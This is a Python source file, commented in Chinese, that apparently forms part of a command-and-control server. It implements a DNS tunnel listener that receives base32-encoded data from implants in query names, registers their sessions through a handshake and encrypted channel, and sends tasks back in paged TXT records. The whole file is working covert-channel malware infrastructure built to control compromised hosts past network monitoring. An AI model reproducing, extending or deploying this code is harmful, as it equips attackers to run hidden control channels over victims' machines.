# -*- coding: utf-8 -*-
"""DNS 隧道监听器（自 listeners.py 拆出，1.0.8）。"""
from .common import *  # noqa: F401,F403
from .http import _unb32



class DnsListener:
    """DNS 隧道：查询名承载上行，TXT 记录承载下行。

    设计约束: 单个 label ≤ 63 字节、整名 ≤ 253 字节，所以分块。
    用 base32(小写) 编码，避免大小写/特殊字符问题（也兼容部分中间件）。

    查询名格式
        <sid16>.<seq2>.<flag>.<b32chunk...>.<domain>
            sid16   会话 ID（由 build_id 确定性派生，与 HTTP 一致）
            seq2    本消息内的分块序号，两位十六进制
            flag    'm' 后续还有分块 / 'l' 最后一块 / 'p' 拉取下一页响应
            b32     该块数据（flag='p' 时为空）

    响应
        最多 16 条 TXT，每条 rdata = page(1) | more(1) | data(≤200)
        客户端若见到 more=1，用 flag='p' 再拉下一页，seq2 即页码。

    定位：低带宽信令通道（上线 / 取任务 / 回传小结果）。大文件走 TCP/HTTP。
    """

    MAX_TXT = 200
    MAX_RECORDS = 16

    # 重组缓冲与分页缓存的硬上限。
    #
    # 原实现用 sid 作唯一键且完全无界：任何人伪造查询就能往 _bufs /
    # _pages 里塞条目，撑爆内存。DNS 是 UDP，源 IP 可以随便伪造，
    # 所以这里的键必须带上 peer_ip，否则同一 sid 的不同来源会互相
    # 拼包、互相覆盖分页，正常载荷反而被搅坏。
    MAX_BUF = 64 * 1024        # 单槽上行重组上限
    MAX_KEYS = 2048            # 槽总数上限，打满整体回收

    def __init__(self, server, host, port, domain):
        self.server = server
        self.host = host
        self.port = port
        self.domain = domain.lower().strip(".")
        self._sock = None
        self._thread = None
        self._bufs = {}      # (sid, peer) -> bytearray   上行重组
        self._pages = {}     # (sid, peer) -> list[bytes] 下行分页缓存
        self._lock = threading.Lock()

    def start(self):
        sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        sock.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        sock.bind((self.host, self.port))
        self._sock = sock
        self._thread = threading.Thread(target=self._loop, daemon=True)
        self._thread.start()
        return sock

    def stop(self):
        if self._sock:
            try:
                self._sock.close()
            except Exception:
                pass

    def _loop(self):
        while True:
            try:
                data, addr = self._sock.recvfrom(4096)
            except OSError:
                return
            try:
                resp = self._handle(data, addr)
                if resp:
                    self._sock.sendto(resp, addr)
            except Exception:
                continue

    # ------------------------------------------------------------ DNS 解析 --
    @staticmethod
    def _parse_query(data):
        if len(data) < 12:
            return None, None
        tid = data[:2]
        if struct.unpack(">H", data[4:6])[0] != 1:
            return tid, None
        i, labels = 12, []
        while i < len(data):
            ln = data[i]
            if ln == 0:
                i += 1
                break
            labels.append(data[i + 1:i + 1 + ln].decode("latin-1"))
            i += 1 + ln
        if i + 4 > len(data):
            return tid, None
        qtype = struct.unpack(">H", data[i:i + 2])[0]
        return tid, (".".join(labels), qtype, i + 4)

    @staticmethod
    def _nxdomain(tid, data):
        return tid + b"\x81\x83" + data[4:6] + b"\x00" * 6

    def _handle(self, data, addr):
        tid, parsed = self._parse_query(data)
        if not tid or not parsed:
            return None
        name, qtype, qend = parsed
        question = data[12:qend]
        lower = name.lower()
        if not lower.endswith("." + self.domain):
            return self._nxdomain(tid, data)
        prefix = lower[:-(len(self.domain) + 1)].split(".")
        if len(prefix) < 3:
            return self._nxdomain(tid, data)

        sid = prefix[0]
        try:
            seq = int(prefix[1], 16)
        except ValueError:
            return self._nxdomain(tid, data)
        flag = prefix[2]
        blob = b""
        if flag != "p" and len(prefix) > 3:
            try:
                blob = _unb32("".join(prefix[3:]))
            except Exception:
                blob = b""

        sess = self.server.registry.get(sid)
        if sess is not None and sess.ip and sess.ip != addr[0]:
            # 名字撞上但来源不同：另一台同 build 的机器，别碰它的通道。
            sess = None
        if sess is None:
            # 会话被 rekey 过（另一台同 build 的机器上线时换过 id），
            # 植入体手里还是编译期算出的老 sid。
            sess = self.server.registry.by_alias(sid, addr[0])
        # 键必须带来源 IP：DNS 走 UDP，源地址可伪造，只用 sid 做键会让
        # 不同来源的包被拼进同一个缓冲区，也能被用来跨源覆盖分页。
        key = (sid, addr[0])

        # ---- 拉取后续响应页 ----
        if flag == "p":
            with self._lock:
                pages = self._pages.get(key) or []
            if seq >= len(pages):
                return self._txt_reply(tid, question, [])
            # base_page=seq：客户端 _assemble(recs, page=seq) 只收
            # rdata[0] == seq 的记录，页码标错就等于这一页白拉。
            return self._txt_reply(tid, question, [pages[seq]],
                                   more=(seq + 1 < len(pages)), base_page=seq)

        # ---- 上行重组 ----
        with self._lock:
            # 槽位打满就整体回收。丢弃所有进行中的重组会打断正在传输的
            # 载荷，但这只会在被刷爆时发生；不回收的话进程直接 OOM。
            if len(self._bufs) + len(self._pages) > self.MAX_KEYS:
                self._bufs.clear()
                self._pages.clear()
            buf = self._bufs.setdefault(key, bytearray())
            if len(buf) + len(blob) > self.MAX_BUF:
                # 超限说明这一槽已经不可信，清掉重来，别让它无限长。
                self._bufs[key] = bytearray()
                return self._empty_reply(tid, question)
            buf += blob
            if flag == "m":
                return self._empty_reply(tid, question)
            payload = bytes(buf)
            self._bufs[key] = bytearray()

        if not payload:
            return self._empty_reply(tid, question)

        # ---- 握手 ----
        # 长度按版本判：v2 载荷 67 字节、v3 载荷 83 字节。写死
        # Handshake.HELLO_LEN 会让线上所有 v2 载荷的握手包被当成数据帧，
        # 走下面的 FrameReader 分支解出一堆垃圾，整条 DNS 通道失联。
        if payload[:2] == b"YJ" \
                and len(payload) == Handshake.hello_len_for(Handshake.peek_version(payload)):
            try:
                ack, ch, build_hex, host_hex = self.server.accept_hello(payload, addr[0], "dns")
            except ProtocolError:
                return self._nxdomain(tid, data)
            # 先按 host_uid 找：同 NAT 出口后面两台机器 sid 和 IP 都撞，
            # 只有握手包里这 16 字节能分开它们。build_id 必须一起传：
            # 同一台机器换过载荷时 host_uid 相同而 build_id 不同，只按
            # host_uid 会挂到旧 build 的会话上，之后每条命令都超时。
            #
            # 会话名和 HTTP 同一规则：v3 客户端用 host_uid 派生 sid3 当查询名，
            # 服务端建会话也必须用它当 id，否则同 NAT 第二台的数据帧仍按
            # 老名字 base_sid 查，只会查到第一台，命令全部超时。
            from ...common.protocol import session_id_for_host
            base_sid = session_id_for(bytes.fromhex(build_hex))
            known_sid = base_sid
            if host_hex:
                known_sid = session_id_for_host(bytes.fromhex(build_hex),
                                                bytes.fromhex(host_hex))
            sess = self.server.registry.by_host(host_hex, addr[0], build_hex) if host_hex else None
            if sess is not None and sess.transport != "dns":
                sess = None
            if sess is None:
                sess = self.server.registry.get(known_sid)
                if sess is not None and (sess.transport != "dns" or (
                        sess.ip and sess.ip != addr[0])):
                    # 同 HTTP：名字撞上但来源不同或是别的传输，别顶掉它的通道。
                    sess = None
            if sess is not None and host_hex and sess.host_uid \
                    and sess.host_uid != host_hex:
                sess = None
            if sess is None:
                sess = self.server.registry.by_alias(known_sid, addr[0])
            if sess is not None and (sess.transport != "dns" or (
                    host_hex and sess.host_uid and sess.host_uid != host_hex)):
                sess = None
            if sess is None:
                # 名字已被另一台占着就派生第二个名字，同键 add 会把那台
                # 真在跑的会话整个顶掉（dict 同键覆盖）。
                new_sid = known_sid
                if self.server.registry.get(new_sid) is not None:
                    from ...common.protocol import session_id_for_ip
                    new_sid = session_id_for_ip(bytes.fromhex(build_hex), addr[0])
                if self.server.registry.get(new_sid) is not None:
                    import uuid
                    new_sid = uuid.uuid4().hex[:16]
                    while self.server.registry.get(new_sid) is not None:
                        new_sid = uuid.uuid4().hex[:16]
                sess = Session(new_sid)
                sess.build_id = build_hex
                sess.transport = "dns"
                sess.ip = addr[0]
                sess.alias = known_sid
                sess.host_uid = host_hex
                # 同 HTTP：注册失败要回 NXDOMAIN 而不是假装握手成功。
                # DNS 没有状态码可用，NXDOMAIN 会让植入体按「解析失败」
                # 走重试路径，比给它一个 ack 然后永远拿不到响应好。
                if not self.server.registry.add(sess):
                    return self._nxdomain(tid, data)
            # 同 TCP/HTTP：只挂 pending，等下一帧解封成功再升级为正式通道。
            sess.pending_channel = ch
            sess.transport = "dns"
            sess.ip = addr[0]
            if host_hex:
                sess.host_uid = host_hex
            sess.alive = True
            sess.last_seen = time.time() * 1000
            self.server.store.log("info", sess.id, "DNS 握手 %s" % addr[0])
            return self._reply_pages(tid, question, key, ack)

        # ---- 数据帧 ----
        # 正式通道还没升级时（刚握完手、首帧未到），只要 pending 在也继续处理：
        # 首帧本身就是「证明持有 psk」的那一帧。
        if sess is None or (not sess.channel and not sess.pending_channel):
            return self._nxdomain(tid, data)
        frames = FrameReader().feed(payload)
        if not frames:
            return self._empty_reply(tid, question)
        sess.last_seen = time.time() * 1000
        # 用 sess.id 而不是查询名里的 sid：会话可能已被 rekey，
        # touch(sid) 会去摸一个不存在的旧 id，判活就白做了。
        self.server.registry.touch(sess.id)
        out = []
        for sealed in frames:
            # 先 pending 后正式通道，能解开 pending 就说明对端持有 psk，升级。
            ch = sess.pending_channel
            pt = None
            if ch is not None:
                try:
                    pt = ch.open(sealed)
                except ProtocolError:
                    pt = None
            if pt is None:
                ch = sess.channel
                if ch is None:
                    continue
                try:
                    pt = ch.open(sealed)
                except ProtocolError:
                    continue
            if ch is sess.pending_channel:
                sess.channel = ch
                sess.pending_channel = None
            try:
                env = parse_envelope(pt)
            except ProtocolError:
                continue
            out.extend(self.server.handle(sess, env))
        blob = b"".join(sess.channel.seal(r) for r in out)
        if not blob:
            return self._empty_reply(tid, question)
        return self._reply_pages(tid, question, key, blob)

    # ------------------------------------------------------------ 响应组装 --
    def _reply_pages(self, tid, question, key, blob):
        # 页数上限必须与客户端 DnsTransport._fetch_pages 的 `page < 16` 对齐。
        # 客户端最多只会来拉 16 页，服务端缓存再多也没人取，只会白占内存
        # （键是 (sid, peer_ip)，UDP 源地址可伪造，缓存本身就是攻击面）。
        max_pages = 16
        chunk = self.MAX_TXT * self.MAX_RECORDS
        pages = [blob[i:i + chunk] for i in range(0, len(blob), chunk)][:max_pages]
        if not pages:
            return self._empty_reply(tid, question)
        with self._lock:
            self._pages[key] = pages
        return self._txt_reply(tid, question, [pages[0]],
                               more=(len(pages) > 1), base_page=0)

    def _txt_reply(self, tid, question, chunks, more=False, base_page=0):
        """组装 TXT 应答。

        base_page 是这一批 chunks 的起始页码，必须写进每条 TXT 的 rdata[0]。

        原实现只写 page_i（chunks 内的下标，恒为 0），而客户端
        DnsTransport._assemble(records, page=seq) 是按「实际页码」过滤的：
        拉第 1 页时它筛 p==1 的记录，服务端却把所有记录都标成 0，
        于是第二页开始的字节全部被客户端丢弃。症状是 DNS 传输下
        任何超过 200*16=3200 字节的响应只剩前 3200 字节，FrameReader
        拿不到完整帧，任务静默丢失（不报错、不重传，控制台永久「已下发」）。
        """
        answers = []
        for page_i, ch in enumerate(chunks):
            for j in range(0, len(ch), self.MAX_TXT):
                part = ch[j:j + self.MAX_TXT]
                rdata = bytes([(base_page + page_i) & 0xFF, 1 if more else 0]) + part
                if len(rdata) > 255:
                    rdata = rdata[:255]
                answers.append(b"\xc0\x0c" +
                               struct.pack(">HHIH", 16, 1, 30, len(rdata)) + rdata)
                if len(answers) >= self.MAX_RECORDS:
                    break
        header = (tid + b"\x81\x80" + struct.pack(">HH", 1, len(answers)) +
                  b"\x00\x00\x00\x00")
        return header + question + b"".join(answers)

    def _empty_reply(self, tid, question):
        return (tid + b"\x81\x80" + struct.pack(">HH", 1, 0) +
                b"\x00\x00\x00\x00" + question)
